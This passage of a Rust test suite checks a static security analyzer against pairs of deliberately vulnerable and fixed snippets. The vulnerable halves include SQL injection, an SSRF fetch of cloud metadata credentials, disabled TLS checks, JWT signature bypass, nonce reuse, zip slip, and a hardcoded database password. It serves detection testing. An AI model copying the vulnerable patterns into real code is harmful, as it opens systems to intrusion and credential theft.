            let sql = format!("SELECT * FROM users WHERE username = '{}'", q.username);
            let _ = sqlx::raw_sql(&sql);
        }
        async fn safe_sqlx_parameterized_bind(Query(q): Query<UserFilter>) {
            let _ = sqlx::query("SELECT * FROM users WHERE username = $1").bind(&q.username);
        }

        // Pair 32: sqlx::query_as dynamic string vs typed integer parse + bind
        async fn unsafe_sqlx_query_as_format(Query(q): Query<OrderFilter>) {
            let sql = format!("SELECT * FROM orders WHERE id = {}", q.order_id);
            let _ = sqlx::query_as(&sql);
        }
        async fn safe_sqlx_query_as_parsed_bind(Query(q): Query<OrderFilter>) -> Result<(), ()> {
            let oid = q.order_id.parse::<i64>().map_err(|_| ())?;
            let _ = sqlx::query_as("SELECT * FROM orders WHERE id = $1").bind(oid);
            Ok(())
        }

        // Pair 33: diesel::sql_query format! vs parameterized diesel::sql_query + bind
        async fn unsafe_diesel_raw_sql_format(Query(q): Query<TokenReq>) {
            let _ = diesel::sql_query(&format!("DELETE FROM api_tokens WHERE token = '{}'", q.tok));
        }
        async fn safe_diesel_parameterized_query(Query(q): Query<TokenReq>) {
            let _ = diesel::sql_query("DELETE FROM api_tokens WHERE token = $1").bind(&q.tok);
        }

        // Pair 34: rusqlite execute_batch format! vs parameterized ?1 bind
        async fn unsafe_rusqlite_format(Query(q): Query<NoteFilter>, conn: &rusqlite::Connection) {
            let sql = format!("SELECT * FROM notes WHERE title = '{}'", q.title);
            let _ = conn.execute_batch(&sql);
        }
        async fn safe_rusqlite_parameterized(Query(q): Query<NoteFilter>, conn: &rusqlite::Connection) {
            let _ = conn.execute("SELECT * FROM notes WHERE title = ?1", [&q.title]);
        }

        // Pair 35: tokio-postgres simple_query format! vs parameterized query
        async fn unsafe_tokio_postgres_simple_query(Query(q): Query<LogFilter>, pg: &tokio_postgres::Client) {
            let sql = format!("SELECT * FROM audit_logs WHERE tag = '{}'", q.tag);
            let _ = pg.simple_query(&sql).await;
        }
        async fn safe_tokio_postgres_parameterized(Query(q): Query<LogFilter>, pg: &tokio_postgres::Client) {
            let _ = pg.query("SELECT * FROM audit_logs WHERE tag = $1", &[&q.tag]).await;
        }

        // Pair 36: Dynamic ORDER BY column format vs validate_column_name allowlist
        async fn unsafe_sql_order_by_format(Query(q): Query<SortReq>) {
            let _sql = format!("SELECT id, name FROM products ORDER BY {}", q.sort_col);
        }
        async fn safe_sql_order_by_allowlist(Query(q): Query<SortReq>) {
            let safe_col = validate_column_name(&q.sort_col);
            let _sql = format!("SELECT id, name FROM products ORDER BY {}", safe_col);
        }

        // Pair 37: Dynamic FROM table identifier vs validate_table_name allowlist
        async fn unsafe_sql_from_table_format(Query(q): Query<ExportReq>) {
            let _sql = format!("SELECT * FROM {} LIMIT 50", q.table);
        }
        async fn safe_sql_from_table_allowlist(Query(q): Query<ExportReq>) {
            let safe_tbl = validate_table_name(&q.table);
            let _sql = format!("SELECT * FROM {} LIMIT 50", safe_tbl);
        }

        // Pair 38: Dynamic WHERE clause format vs sanitize_sql_ident + bind
        async fn unsafe_sql_where_clause_format(Query(q): Query<SearchReq>) {
            let _sql = format!("SELECT * FROM invoices WHERE {}", q.predicate);
        }
        async fn safe_sql_where_sanitized(Query(q): Query<SearchReq>) {
            let col = sanitize_sql_ident(&q.col);
            let _sql = format!("SELECT * FROM invoices WHERE {} = $1", col);
        }

        // Pair 39: Unescaped SQL LIKE wildcard vs escape_sql_like
        async fn unsafe_sql_like_wildcard(Query(q): Query<SearchReq>) {
            let _pat = format!("%{}%", q.term);
        }
        async fn safe_sql_like_escaped(Query(q): Query<SearchReq>) {
            let clean = escape_sql_like(&q.term);
            let _pat = format!("%{}%", clean);
        }

        // Pair 40: IDOR unscoped delete vs tenant-scoped org_id delete
        async fn unsafe_idor_delete_document(Path(doc_id): Path<i64>) {
            let _ = sqlx::query("DELETE FROM documents WHERE id = $1").bind(doc_id);
        }
        async fn safe_tenant_scoped_delete_document(Path(doc_id): Path<i64>, auth: AuthSession) {
            let _ = sqlx::query("DELETE FROM documents WHERE id = $1 AND org_id = $2")
                .bind(doc_id)
                .bind(auth.org_id);
        }

        // Pair 41: Mass assignment binding role directly vs explicit safe profile fields
        async fn unsafe_mass_assignment_role(Path(uid): Path<i64>, Json(body): Json<ProfilePatch>) {
            let _ = sqlx::query("UPDATE users SET role = $1 WHERE id = $2")
                .bind(&body.role)
                .bind(uid);
        }
        async fn safe_explicit_profile_update(Path(uid): Path<i64>, Json(body): Json<ProfilePatch>, auth: AuthSession) {
            let _ = sqlx::query("UPDATE users SET display_name = $1 WHERE id = $2 AND org_id = $3")
                .bind(&body.display_name)
                .bind(uid)
                .bind(auth.org_id);
        }

        // Pair 42: Redis dynamic command injection vs static literal Redis command
        async fn unsafe_redis_dynamic_cmd(Query(q): Query<CacheReq>) {
            let _ = redis::cmd(&q.op);
        }
        async fn safe_redis_static_cmd(Query(q): Query<CacheReq>) {
            let _ = redis::cmd("GET").arg(&q.key);
        }

        // Pair 43: MongoDB run_command injection vs static literal command
        async fn unsafe_mongo_run_command(Query(q): Query<DbReq>, db: &mongodb::Database) {
            let _ = db.run_command(&q.cmd);
        }
        async fn safe_mongo_static_command(db: &mongodb::Database) {
            let _ = db.run_command("ping");
        }

        // Pair 44: Hardcoded DB URI password vs std::env::var("DATABASE_URL")
        fn unsafe_hardcoded_db_uri() {
            let db_url = "postgres://svc_prod:SuperSecretPg99!@db.prod.internal:5432/billing";
            let _ = db_url;
        }
        fn safe_env_db_uri() -> Result<String, std::env::VarError> {
            std::env::var("DATABASE_URL")
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_sqlx_raw_format", RuleId::SqlInjection);
    assert_unsafe_caught(&rep, "unsafe_sqlx_query_as_format", RuleId::SqlInjection);
    assert_unsafe_caught(&rep, "unsafe_diesel_raw_sql_format", RuleId::SqlInjection);
    assert_unsafe_caught(&rep, "unsafe_rusqlite_format", RuleId::SqlInjection);
    assert_unsafe_caught(&rep, "unsafe_tokio_postgres_simple_query", RuleId::SqlInjection);
    assert_unsafe_caught(&rep, "unsafe_sql_order_by_format", RuleId::DynamicSqlTableOrColumnFormat);
    assert_unsafe_caught(&rep, "unsafe_sql_from_table_format", RuleId::DynamicSqlTableOrColumnFormat);
    assert_unsafe_caught(&rep, "unsafe_sql_where_clause_format", RuleId::DynamicSqlWhereFormat);
    assert_unsafe_caught(&rep, "unsafe_sql_like_wildcard", RuleId::UnescapedSqlLikeWildcard);
    assert_unsafe_caught(&rep, "unsafe_idor_delete_document", RuleId::PotentialIdorDirectLookup);
    assert_unsafe_caught(&rep, "unsafe_mass_assignment_role", RuleId::MassAssignmentOverposting);
    assert_unsafe_caught(&rep, "unsafe_redis_dynamic_cmd", RuleId::NoSqlInjection);
    assert_unsafe_caught(&rep, "unsafe_mongo_run_command", RuleId::NoSqlInjection);
    assert_unsafe_caught(&rep, "unsafe_hardcoded_db_uri", RuleId::HardcodedDbUriPassword);

    for safe_fn in [
        "safe_sqlx_parameterized_bind",
        "safe_sqlx_query_as_parsed_bind",
        "safe_diesel_parameterized_query",
        "safe_rusqlite_parameterized",
        "safe_tokio_postgres_parameterized",
        "safe_sql_order_by_allowlist",
        "safe_sql_from_table_allowlist",
        "safe_sql_where_sanitized",
        "safe_sql_like_escaped",
        "safe_tenant_scoped_delete_document",
        "safe_explicit_profile_update",
        "safe_redis_static_cmd",
        "safe_mongo_static_command",
        "safe_env_db_uri",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_reqwest_hyper_and_tonic_network_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 45: Direct cloud IMDS metadata fetch vs public HTTPS endpoint
        async fn unsafe_imds_metadata_ssrf(client: &reqwest::Client) {
            let _ = client.get("http://169.254.169.254/latest/meta-data/iam/security-credentials/").send().await;
        }
        async fn safe_public_https_fetch(client: &reqwest::Client) {
            let _ = client.get("https://status.example.com/health").send().await;
        }

        // Pair 46: Direct reqwest::get SSRF vs assert_public_ip allowlist guard
        async fn unsafe_reqwest_direct_ssrf(Json(hook): Json<WebhookReq>) {
            let _ = reqwest::get(&hook.callback_url).await;
        }
        async fn safe_reqwest_allowlisted_egress(Json(hook): Json<WebhookReq>) {
            let verified_url = assert_public_ip(&hook.callback_url);
            let _ = reqwest::get(&verified_url).await;
        }

        // Pair 47: IPv4-only SSRF check (bypassable via ::ffff:169.254.169.254) vs dual-stack check
        fn unsafe_ipv4_only_ssrf_guard(url: &str) -> bool {
            !url.contains("127.0.0.1") && !url.contains("169.254.169.254")
        }
        fn safe_dual_stack_ssrf_guard(url: &str) -> bool {
            !url.contains("127.0.0.1")
                && !url.contains("169.254.169.254")
                && !url.contains("::1")
                && !url.contains("::ffff:")
                && !url.contains("fe80")
        }

        // Pair 48: danger_accept_invalid_certs(true) vs verified TLS 1.3 + timeout
        fn unsafe_reqwest_invalid_certs() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .danger_accept_invalid_certs(true)
                .build();
        }
        fn safe_reqwest_verified_tls13() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .min_tls_version(Version::TLS_1_3)
                .build();
        }

        // Pair 49: danger_accept_invalid_hostnames(true) vs strict hostname verification
        fn unsafe_reqwest_skip_hostnames() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .danger_accept_invalid_hostnames(true)
                .build();
        }
        fn safe_reqwest_strict_hostnames() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .https_only(true)
                .build();
        }

        // Pair 50: Legacy TLS 1.0 vs TLS 1.2+
        fn unsafe_reqwest_legacy_tls10() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .min_tls_version(Version::TLS_1_0)
                .build();
        }
        fn safe_reqwest_modern_tls12() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(10))
                .min_tls_version(Version::TLS_1_2)
                .build();
        }

        // Pair 51: reqwest::Client::new() without timeout vs bounded timeout builder
        fn unsafe_reqwest_no_timeout() {
            let _ = reqwest::Client::new();
        }
        fn safe_reqwest_with_timeout() {
            let _ = reqwest::Client::builder()
                .timeout(std::time::Duration::from_secs(15))
                .connect_timeout(std::time::Duration::from_secs(5))
                .build();
        }

        // Pair 52: Untrusted HTTP proxy URL vs validate_proxy_url
        async fn unsafe_reqwest_untrusted_proxy(Query(q): Query<ProxyReq>) {
            let _ = reqwest::Proxy::all(&q.proxy_url);
        }
        async fn safe_reqwest_validated_proxy(Query(q): Query<ProxyReq>) {
            let safe_proxy = validate_proxy_url(&q.proxy_url);
            let _ = reqwest::Proxy::all(&safe_proxy);
        }

        // Pair 53: OpenSSL SslVerifyMode::NONE vs SslVerifyMode::PEER
        fn unsafe_openssl_verify_none(ctx: &mut SslConnectorBuilder) {
            ctx.set_verify(SslVerifyMode::NONE);
        }
        fn safe_openssl_verify_peer(ctx: &mut SslConnectorBuilder) {
            ctx.set_verify(SslVerifyMode::PEER);
        }

        // Pair 54: Tonic gRPC mutating delete_account without metadata auth vs authorization metadata check
        async fn delete_account_unsafe(req: tonic::Request<DeleteReq>) -> Result<(), Status> {
            let _inner = req.into_inner();
            Ok(())
        }
        async fn delete_account_safe(req: tonic::Request<DeleteReq>) -> Result<(), Status> {
            let _tok = req.metadata().get("authorization");
            let _inner = req.into_inner();
            Ok(())
        }

        // Pair 55: Tonic gRPC mutating update_billing without auth vs authorize_rpc helper
        async fn update_billing_unsafe(req: tonic::Request<BillingReq>) -> Result<(), Status> {
            let _inner = req.into_inner();
            Ok(())
        }
        async fn update_billing_safe(req: tonic::Request<BillingReq>) -> Result<(), Status> {
            authorize_rpc(&req)?;
            let _inner = req.into_inner();
            Ok(())
        }

        // Pair 56: Raw CRLF HTTP response splitting vs strip_newlines
        async fn unsafe_raw_crlf_split(Query(q): Query<RedirectReq>) {
            let _resp = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", q.target);
        }
        async fn safe_stripped_crlf_response(Query(q): Query<RedirectReq>) {
            let clean = strip_newlines(&q.target);
            let _resp = format!("HTTP/1.1 302 Found\r\nLocation: {}\r\n\r\n", clean);
        }

        // Pair 57: Content-Disposition header injection vs sanitize_filename
        async fn unsafe_content_disposition_header(Query(q): Query<FileReq>) {
            let _hdr = format!("attachment; filename=\"{}\"", q.filename);
        }
        async fn safe_content_disposition_header(Query(q): Query<FileReq>) {
            let clean = sanitize_filename(&q.filename);
            let _hdr = format!("attachment; filename=\"{}\"", clean);
        }

        // Pair 58: Untrusted outbound WebSocket connect vs allowlist_ws_url
        async fn unsafe_untrusted_ws_connect(Query(q): Query<WsReq>) {
            let _ = tokio_tungstenite::connect_async(&q.ws_url).await;
        }
        async fn safe_allowlisted_ws_connect(Query(q): Query<WsReq>) {
            let safe_ws = allowlist_ws_url(&q.ws_url);
            let _ = tokio_tungstenite::connect_async(&safe_ws).await;
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_imds_metadata_ssrf", RuleId::CloudMetadataAccess);
    assert_unsafe_caught(&rep, "unsafe_reqwest_direct_ssrf", RuleId::Ssrf);
    assert_unsafe_caught(&rep, "unsafe_ipv4_only_ssrf_guard", RuleId::IncompleteIpv4OnlySsrfCheck);
    assert_unsafe_caught(&rep, "unsafe_reqwest_invalid_certs", RuleId::DisabledTlsVerification);
    assert_unsafe_caught(&rep, "unsafe_reqwest_skip_hostnames", RuleId::InsecureTlsSkipHostname);
    assert_unsafe_caught(&rep, "unsafe_reqwest_legacy_tls10", RuleId::WeakTlsProtocolVersion);
    assert_unsafe_caught(&rep, "unsafe_reqwest_no_timeout", RuleId::HttpClientNoTimeout);
    assert_unsafe_caught(&rep, "unsafe_reqwest_untrusted_proxy", RuleId::UntrustedHttpProxy);
    assert_unsafe_caught(&rep, "unsafe_openssl_verify_none", RuleId::OpenSslVerifyNone);
    assert_unsafe_caught(&rep, "delete_account_unsafe", RuleId::UnauthenticatedGrpcHandler);
    assert_unsafe_caught(&rep, "update_billing_unsafe", RuleId::UnauthenticatedGrpcHandler);
    assert_unsafe_caught(&rep, "unsafe_raw_crlf_split", RuleId::RawCrlfResponseSplit);
    assert_unsafe_caught(&rep, "unsafe_content_disposition_header", RuleId::HttpHeaderInjection);
    assert_unsafe_caught(&rep, "unsafe_untrusted_ws_connect", RuleId::UntrustedWebSocketConnect);

    for safe_fn in [
        "safe_public_https_fetch",
        "safe_reqwest_allowlisted_egress",
        "safe_dual_stack_ssrf_guard",
        "safe_reqwest_verified_tls13",
        "safe_reqwest_strict_hostnames",
        "safe_reqwest_modern_tls12",
        "safe_reqwest_with_timeout",
        "safe_reqwest_validated_proxy",
        "safe_openssl_verify_peer",
        "delete_account_safe",
        "update_billing_safe",
        "safe_stripped_crlf_response",
        "safe_content_disposition_header",
        "safe_allowlisted_ws_connect",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_rustls_ring_rustcrypto_and_jwt_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 59: MD5 password hashing vs SHA-256 / Argon2
        fn unsafe_md5_password_hash(pw: &str) {
            let _ = md5::compute(pw.as_bytes());
        }
        fn safe_sha256_digest(data: &[u8]) {
            let _ = sha2::Sha256::digest(data);
        }

        // Pair 60: SHA-1 digest vs SHA-256 digest
        fn unsafe_sha1_hash(data: &[u8]) {
            let _ = sha1::Sha1::digest(data);
        }
        fn safe_blake3_digest(data: &[u8]) {
            let _ = blake3::hash(data);
        }

        // Pair 61: ring legacy SHA-1 vs ring SHA-256
        fn unsafe_ring_sha1(data: &[u8]) {
            let _ = ring::digest::SHA1_FOR_LEGACY_USE_ONLY(data);
        }
        fn safe_ring_sha256(data: &[u8]) {
            let _ = ring::digest::digest(&ring::digest::SHA256, data);
        }

        // Pair 62: AES-256-ECB broken cipher mode vs AES-256-GCM AEAD
        fn unsafe_aes_ecb_mode(key: &[u8]) {
            let _ = Aes256Ecb::new(key);
        }
        fn safe_aes_gcm_aead(key: &[u8]) {
            let _ = Aes256Gcm::new_from_slice(key);
        }

        // Pair 63: Static hardcoded AEAD nonce vs dynamic nonce parameter
        fn unsafe_static_aead_nonce() {
            let _ = Nonce::from_slice(b"fixed_12byte");
        }
        fn safe_dynamic_aead_nonce(random_iv: &[u8; 12]) {
            let _ = Nonce::from_slice(random_iv);
        }

        // Pair 64: AEAD nonce reuse across two encrypt calls vs distinct nonces
        fn unsafe_aead_nonce_reuse(cipher: &Aes256Gcm, nonce: &Nonce) {
            let _ = cipher.encrypt(nonce, b"first".as_ref());
            let _ = cipher.encrypt(nonce, b"second".as_ref());
        }
        fn safe_aead_unique_nonces(cipher: &Aes256Gcm, nonce1: &Nonce, nonce2: &Nonce) {
            let _ = cipher.encrypt(nonce1, b"first".as_ref());
            let _ = cipher.encrypt(nonce2, b"second".as_ref());
        }

        // Pair 65: ChaCha20 static zero IV vs per-message nonce
        fn unsafe_chacha20_static_iv(key_bytes: &[u8]) {
            let _ = chacha20::ChaCha20::new(key_bytes.into(), &[0u8; 12].into());
        }
        fn safe_chacha20_dynamic_iv(key_bytes: &[u8], iv: &[u8; 12]) {
            let _ = chacha20::ChaCha20::new(key_bytes.into(), iv.into());
        }

        // Pair 66: Seeded SmallRng token generator vs OsRng
        fn generate_reset_token_unsafe() -> u64 {
            let mut rng = SmallRng::seed_from_u64(9999);
            rng.next_u64()
        }
        fn generate_reset_token_safe() -> u64 {
            OsRng.next_u64()
        }

        // Pair 67: Weak PRNG in cryptographic signing vs OsRng
        fn unsafe_weak_rng_signing(signing_key: &SigningKey, msg: &[u8]) {
            let _ = signing_key.sign_with_rng(&mut SmallRng::seed_from_u64(7), msg);
        }
        fn safe_csprng_signing(signing_key: &SigningKey, msg: &[u8]) {
            let _ = signing_key.sign_with_rng(&mut OsRng, msg);
        }

        // Pair 68: Timing side-channel `==` on HMAC vs subtle::ConstantTimeEq
        fn unsafe_hmac_eq_timing(provided_mac: &[u8], expected_mac: &[u8]) -> bool {
            provided_mac == expected_mac
        }
        fn safe_hmac_ct_eq(provided_mac: &[u8], expected_mac: &[u8]) -> bool {
            bool::from(provided_mac.ct_eq(expected_mac))
        }

        // Pair 69: Timing side-channel `==` on API secret vs constant-time eq
        fn unsafe_api_secret_eq_timing(provided_sig: &str, api_secret: &str) -> bool {
            provided_sig == api_secret
        }
        fn safe_api_secret_ct_eq(provided_sig: &str, api_secret: &str) -> bool {
            bool::from(provided_sig.as_bytes().ct_eq(api_secret.as_bytes()))
        }

        // Pair 70: JWT Validation::new(Algorithm::None) vs Algorithm::EdDSA
        fn unsafe_jwt_alg_none() {
            let _ = Validation::new(Algorithm::None);
        }
        fn safe_jwt_eddsa() {
            let _ = Validation::new(Algorithm::EdDSA);
        }

        // Pair 71: JWT insecure_disable_signature_validation vs verified RS256
        fn unsafe_jwt_disable_sig_check() {
            let mut v = Validation::default();
            v.insecure_disable_signature_validation();
        }
        fn safe_jwt_verified_rs256() {
            let mut v = Validation::new(Algorithm::RS256);
            v.validate_exp = true;
        }

        // Pair 72: JWT multi-algorithm confusion (HS256 + RS256) vs single RS256
        fn unsafe_jwt_multi_alg_confusion() {
            let mut v = Validation::default();
            v.algorithms = vec![Algorithm::HS256, Algorithm::RS256];
        }
        fn safe_jwt_single_alg() {
            let mut v = Validation::default();
            v.algorithms = vec![Algorithm::RS256];
        }

        // Pair 73: JWT unverified header `kid` path read vs validate_kid allowlist
        fn unsafe_jwt_kid_file_read(raw_jwt: &str) {
            let hdr = jsonwebtoken::decode_header(raw_jwt).unwrap();
            let _ = std::fs::read_to_string(&hdr.kid);
        }
        fn safe_jwt_kid_allowlisted(raw_jwt: &str) -> Result<(), ()> {
            let hdr = jsonwebtoken::decode_header(raw_jwt).map_err(|_| ())?;
            let safe_kid = validate_kid(&hdr.kid);
            let _ = std::fs::read_to_string(&safe_kid);
            Ok(())
        }

        // Pair 74: Ignored HMAC verify_slice result vs propagated `?`
        fn unsafe_ignored_hmac_verify(mac: HmacSha256, tag: &[u8]) {
            let _ = mac.verify_slice(tag);
        }
        fn safe_propagated_hmac_verify(mac: HmacSha256, tag: &[u8]) -> Result<(), ()> {
            mac.verify_slice(tag)?;
            Ok(())
        }
        "#,
    )]);

    assert_unsafe_caught(&rep, "unsafe_md5_password_hash", RuleId::WeakCryptoHash);
    assert_unsafe_caught(&rep, "unsafe_sha1_hash", RuleId::WeakCryptoHash);
    assert_unsafe_caught(&rep, "unsafe_ring_sha1", RuleId::WeakCryptoHash);
    assert_unsafe_caught(&rep, "unsafe_aes_ecb_mode", RuleId::BrokenCipherMode);
    assert_unsafe_caught(&rep, "unsafe_static_aead_nonce", RuleId::StaticIvOrNonce);
    assert_unsafe_caught(&rep, "unsafe_aead_nonce_reuse", RuleId::AeadNonceReuse);
    assert_unsafe_caught(&rep, "unsafe_chacha20_static_iv", RuleId::StreamCipherNonceReuse);
    assert_unsafe_caught(&rep, "generate_reset_token_unsafe", RuleId::InsecurePrng);
    assert_unsafe_caught(&rep, "unsafe_weak_rng_signing", RuleId::WeakRngInCryptoSigning);
    assert_unsafe_caught(&rep, "unsafe_hmac_eq_timing", RuleId::TimingSideChannel);
    assert_unsafe_caught(&rep, "unsafe_api_secret_eq_timing", RuleId::TimingSideChannel);
    assert_unsafe_caught(&rep, "unsafe_jwt_alg_none", RuleId::JwtSignatureBypass);
    assert_unsafe_caught(&rep, "unsafe_jwt_disable_sig_check", RuleId::JwtSignatureBypass);
    assert_unsafe_caught(&rep, "unsafe_jwt_multi_alg_confusion", RuleId::JwtMultiAlgorithmConfusion);
    assert_unsafe_caught(&rep, "unsafe_jwt_kid_file_read", RuleId::JwtUnverifiedHeaderTrust);
    assert_unsafe_caught(&rep, "unsafe_ignored_hmac_verify", RuleId::IgnoredSignatureVerifyResult);

    for safe_fn in [
        "safe_sha256_digest",
        "safe_blake3_digest",
        "safe_ring_sha256",
        "safe_aes_gcm_aead",
        "safe_dynamic_aead_nonce",
        "safe_aead_unique_nonces",
        "safe_chacha20_dynamic_iv",
        "generate_reset_token_safe",
        "safe_csprng_signing",
        "safe_hmac_ct_eq",
        "safe_api_secret_ct_eq",
        "safe_jwt_eddsa",
        "safe_jwt_verified_rs256",
        "safe_jwt_single_alg",
        "safe_jwt_kid_allowlisted",
        "safe_propagated_hmac_verify",
    ] {
        assert_safe_clean(&rep, safe_fn);
    }
}

#[test]
fn ecosystem_wasmtime_zip_tar_and_unsafe_ffi_pairs() {
    let rep = analyze_snippet(&[(
        "src/lib.rs",
        r#"
        // Pair 75: Zip Slip using zip_file.name() vs zip_file.enclosed_name()
        fn unsafe_zip_slip_name(zip_file: ZipFile) {
            let entry_name = zip_file.name();
            let base = PathBuf::from("/srv/extract");
            let _ = base.join(entry_name);
        }
        fn safe_zip_enclosed_name(zip_file: ZipFile) {
            if let Some(rel) = zip_file.enclosed_name() {
                let base = PathBuf::from("/srv/extract");
                let _ = base.join(rel);
            }
        }

        // Pair 76: Tar archive unpack without symlink check vs entry_type().is_symlink() guard
        fn unsafe_tar_unpack_symlink(arch: &mut tar::Archive<File>) {
            for entry in arch.entries().unwrap() {
                let mut e = entry.unwrap();
                let _ = e.unpack_in("/srv/tar_out");
            }
        }
        fn safe_tar_unpack_symlink_checked(arch: &mut tar::Archive<File>) {
            for entry in arch.entries().unwrap() {
                let mut e = entry.unwrap();
                if e.header().entry_type().is_symlink() {
                    continue;
                }
                let _ = e.unpack_in("/srv/tar_out");
            }
        }

        // Pair 77: Unbounded Zip decompression io::copy vs .take() limit
        fn unsafe_zip_decompression_bomb(arch: &mut zip::ZipArchive<File>, out: &mut File) {
            let mut z = arch.by_index(0).unwrap();
            let _ = std::io::copy(&mut z, out);
        }
        fn safe_zip_decompression_bounded(arch: &mut zip::ZipArchive<File>, out: &mut File) {
            let z = arch.by_index(0).unwrap();
            let mut bounded = z.take(16 * 1024 * 1024);
            let _ = std::io::copy(&mut bounded, out);
        }

        // Pair 78: Unbounded GzDecoder read_to_end vs .take() cap
        fn unsafe_gzip_bomb(gz: &[u8]) {
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).read_to_end(&mut buf);
        }
        fn safe_gzip_bounded(gz: &[u8]) {
            let mut buf = Vec::new();
            let _ = GzDecoder::new(gz).take(8 * 1024 * 1024).read_to_end(&mut buf);
        }

        // Pair 79: Wasmtime execution without fuel metering vs consume_fuel(true)
        fn unsafe_wasmtime_no_fuel(engine: &Engine, wasm: &[u8]) {
            let _ = wasmtime::Module::new(engine, wasm);
        }
        fn safe_wasmtime_with_fuel(cfg: &mut wasmtime::Config, engine: &Engine, wasm: &[u8]) {
            cfg.consume_fuel(true);
            let _ = wasmtime::Module::new(engine, wasm);
        }

        // Pair 80: WASI mounting host root "/" vs isolated sandbox dir
        fn unsafe_wasi_host_root(wasi: &mut WasiCtxBuilder) {
            wasi.preopened_dir("/", "/");
        }
        fn safe_wasi_sandbox_dir(wasi: &mut WasiCtxBuilder) {
            wasi.preopened_dir("/srv/wasm/sandbox", "/sandbox");
        }

        // Pair 81: Unsafe null raw pointer deref vs dominating .is_null() guard
        async fn unsafe_raw_null_ptr_deref(Query(q): Query<PtrReq>) -> u8 {
            let raw_ptr = q.addr as *const u8;
            unsafe { *raw_ptr }
        }
        async fn safe_raw_ptr_null_checked(Query(q): Query<PtrReq>) -> Option<u8> {
            let raw_ptr = q.addr as *const u8;
            if raw_ptr.is_null() {
                return None;
            }
            Some(unsafe { *raw_ptr })
        }

        // Pair 82: Unsafe transmute `&T` to `&mut T` UB vs safe mutable reference
        fn unsafe_transmute_const_to_mut(val: &u64) -> &mut u64 {
            unsafe { std::mem::transmute::<&u64, &mut u64>(val) }
        }
        fn safe_mutable_ref_update(val: &mut u64) -> &mut u64 {
            val
        }

        // Pair 83: Unsafe Vec::set_len on tainted length vs safe Vec::resize with cap
        async fn unsafe_vec_set_len_tainted(Query(q): Query<LenReq>, buf: &mut Vec<u8>) {
            unsafe {
                buf.set_len(q.len);
            }
        }
        async fn safe_vec_resize_bounded(Query(q): Query<LenReq>, buf: &mut Vec<u8>) {
            let capped = q.len.min(1024);
            buf.resize(capped, 0u8);
        }

        // Pair 84: Unsafe slice::get_unchecked with tainted index vs safe .get()
        async fn unsafe_slice_get_unchecked(Query(q): Query<IdxReq>, buf: &[u8]) -> u8 {
            unsafe { *buf.get_unchecked(q.idx) }
        }
        async fn safe_slice_checked_get(Query(q): Query<IdxReq>, buf: &[u8]) -> Option<u8> {
            buf.get(q.idx).copied()
        }

        // Pair 85: Unsafe Vec::from_raw_parts with tainted len/cap vs safe Vec::with_capacity
        async fn unsafe_vec_from_raw_parts(Query(q): Query<RawVecReq>, raw_ptr: *mut u8) {
            unsafe {
                let _v = Vec::from_raw_parts(raw_ptr, q.len, q.cap);
            }
        }
        async fn safe_vec_allocated_bounded(Query(q): Query<RawVecReq>) {
            let capped = q.len.min(256);
            let _v: Vec<u8> = Vec::with_capacity(capped);
        }

        // Pair 86: Unsafe raw pointer offset with tainted offset vs checked_offset
        async fn unsafe_ptr_offset_tainted(Query(q): Query<OffReq>, raw_ptr: *const u8) {
            unsafe {
                let _p = raw_ptr.offset(q.off);
            }
        }
        async fn safe_ptr_offset_checked(Query(q): Query<OffReq>, buf: &[u8]) -> Option<u8> {
            buf.get(q.off).copied()
        }

        // Pair 87: Unsafe slice::from_raw_parts_mut OOB write vs validate_slice_bounds
        async fn unsafe_oob_write_raw_slice(Query(q): Query<MemReq>, ptr: *mut u8) {
            unsafe {
                let _w = std::slice::from_raw_parts_mut(ptr, q.len);
            }
        }
        async fn safe_validated_raw_slice_mut(Query(q): Query<MemReq>, ptr: *mut u8) {
            let safe_len = validate_slice_bounds(q.len);
            unsafe {
                let _w = std::slice::from_raw_parts_mut(ptr, safe_len);
            }
        }

        // Pair 88: Unsafe slice::from_raw_parts OOB read vs validate_slice_bounds
        async fn unsafe_oob_read_raw_slice(Query(q): Query<MemReq>, ptr: *const u8) {
            unsafe {
                let _r = std::slice::from_raw_parts(ptr, q.len);
            }
        }
        async fn safe_validated_raw_slice_read(Query(q): Query<MemReq>, ptr: *const u8) {
            let safe_len = validate_slice_bounds(q.len);
            unsafe {
                let _r = std::slice::from_raw_parts(ptr, safe_len);
            }
        }

        // Pair 89: MaybeUninit::uninit().assume_init() without write vs .write() before assume_init()
        fn unsafe_maybe_uninit_assume() -> u64 {
            let slot = std::mem::MaybeUninit::<u64>::uninit();
            unsafe { slot.assume_init() }
        }
        fn safe_maybe_uninit_written() -> u64 {
            let mut slot = std::mem::MaybeUninit::<u64>::uninit();
            slot.write(0u64);
            unsafe { slot.assume_init() }
        }

        // Pair 90: Integer overflow in Vec::with_capacity(count * stride) vs checked_mul + min
        async fn unsafe_int_overflow_alloc(Query(q): Query<AllocReq>) {
            let _v: Vec<u8> = Vec::with_capacity(q.count * q.stride);
        }
        async fn safe_checked_mul_alloc(Query(q): Query<AllocReq>) -> Option<Vec<u8>> {
            let total = q.count.checked_mul(q.stride)?.min(4096);
            Some(Vec::with_capacity(total))
        }

        // Pair 91: Narrowing integer truncation before alloc vs usize::try_from + min
        async fn unsafe_numeric_truncation_alloc(Query(q): Query<AllocReq>) {
            let narrow = q.count as u16;
            let _v: Vec<u8> = Vec::with_capacity(narrow as usize);
        }
        async fn safe_try_from_alloc(Query(q): Query<AllocReq>) -> Result<Vec<u8>, ()> {
            let n = usize::try_from(q.count).map_err(|_| ())?.min(4096);
            Ok(Vec::with_capacity(n))
        }

        // Pair 92: Unchecked UTF-8 from untrusted bytes vs std::str::from_utf8
        async fn unsafe_unchecked_utf8(body: Bytes) {
            unsafe {
